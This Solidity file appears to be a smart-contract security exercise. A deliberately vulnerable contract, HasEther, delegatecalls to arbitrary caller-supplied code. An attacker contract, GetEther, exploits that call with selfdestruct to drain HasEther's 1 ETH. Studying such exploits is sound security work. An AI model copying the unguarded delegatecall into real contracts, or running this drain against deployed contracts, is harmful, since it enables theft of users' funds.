// SPDX-License-Identifier: AGPL-3.0-only
pragma solidity 0.8.28;

import {console} from "forge-std/console.sol";

contract GetEther {
    
    function getEther(HasEther hasEther) external {
        // We tell HasEther to delegatecall back to this contract.
        // It will execute transferAll() using its own balance and storage context.
        hasEther.action(address(this), abi.encodeWithSignature("attack()"));
    }

    function attack() external {
        // Since this is a delegatecall, 'this' is HasEther.
        // selfdestruct will move all 1 ETH from HasEther to this contract (msg.sender).
        selfdestruct(payable(msg.sender));
    }

    // Required to recieve the Ether if you send it ot address(this) instead of tx.origin
    receive() external payable {}
}

contract HasEther {

    error NotEnoughEther();

    constructor() payable {
        require(address(this).balance == 1 ether, NotEnoughEther());
    }

    function action(address to, bytes memory data) external {
        (bool success, ) = address(to).delegatecall(data);
        require(success, "Action failed");
    }
}